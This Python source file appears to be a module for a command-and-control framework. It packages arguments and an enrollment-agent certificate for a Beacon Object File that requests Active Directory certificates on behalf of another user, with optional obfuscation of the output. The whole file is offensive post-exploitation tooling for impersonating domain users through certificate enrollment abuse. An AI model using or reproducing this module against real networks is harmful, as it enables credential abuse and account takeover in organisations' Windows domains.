import base64
from pathlib import Path

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.bof_packer import Packer


class Module:
    """adcs_request_on_behalf reads the enrollment-agent .pfx bytes from the
    operator's filesystem and ships them to the BOF — see entry.c
    (``enrollmentCert = (byte *)BeaconDataExtract(&parser, &cbenrollmentCert)``)."""

    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        arch = context.params.get("Architecture", "x64")
        bof_ref = (
            context.module.bof.x64 if arch == "x64" else context.module.bof.x86
        )
        bof_data = context.read_source_bytes(bof_ref)
        b64_bof_data = base64.b64encode(bof_data).decode("utf-8")

        packer = Packer()
        packer.addWstr(context.params.get("TemplateName", ""))
        packer.addWstr(context.params.get("UserName", ""))
        packer.addstr(context.params.get("DownloadName", ""))

        cert_path = context.params.get("EnrollmentCertPath", "") or ""
        cert_bytes = Path(cert_path).read_bytes() if cert_path else b""
        packer.addbytes(cert_bytes)

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=b64_bof_data,
            hex_data=packer.getbuffer_data(),
            beacon_language=context.beacon_language,
            obfuscate=context.obfuscate,
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
